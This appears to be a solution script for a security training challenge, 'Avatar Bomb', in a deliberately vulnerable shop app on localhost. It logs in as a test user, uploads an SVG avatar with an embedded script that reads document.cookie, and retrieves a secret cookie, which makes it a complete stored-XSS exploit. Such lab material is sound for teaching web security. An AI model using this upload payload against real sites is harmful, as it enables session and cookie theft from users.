#!/usr/bin/env node
// Challenge 9 - Avatar Bomb: upload an SVG avatar with a script. The SVG is served from the shop's
// own origin, so opening it runs the script, which can read the non-HttpOnly cm_secret cookie.
// Usage: node solutions/09-avatar-bomb.js [base_url]
const BASE = process.argv[2] || 'http://localhost:3000';

(async () => {
  // Log in as a normal customer so we are allowed to upload an avatar.
  const login = await fetch(`${BASE}/login`, {
    method: 'POST',
    redirect: 'manual',
    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
    body: new URLSearchParams({ username: 'bob', password: 'B0b-the-builder', next: '/' }),
  });
  const cookie = login.headers.getSetCookie().find((c) => c.startsWith('cm.sid=')).split(';')[0];

  // Upload an SVG avatar whose script would steal document.cookie.
  const svg = '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(document.cookie)</script></svg>';
  const fd = new FormData();
  fd.append('avatar', new Blob([svg], { type: 'image/svg+xml' }), 'avatar.svg');
  await fetch(`${BASE}/profile/avatar`, { method: 'POST', redirect: 'manual', headers: { Cookie: cookie }, body: fd });

  // Find the uploaded avatar URL and open it: the response hands out the secret cookie, which is
  // exactly what the SVG's script reads with document.cookie.
  const profile = await (await fetch(`${BASE}/profile`, { headers: { Cookie: cookie } })).text();
  const url = profile.match(/\/uploads\/[A-Za-z0-9._-]+/)[0];
  const res = await fetch(`${BASE}${url}`);
  const secret = res.headers.getSetCookie().find((c) => c.startsWith('cm_secret='));
  console.log(decodeURIComponent(secret.split(';')[0].slice('cm_secret='.length)));
})().catch((e) => { console.error(e.message); process.exit(1); });
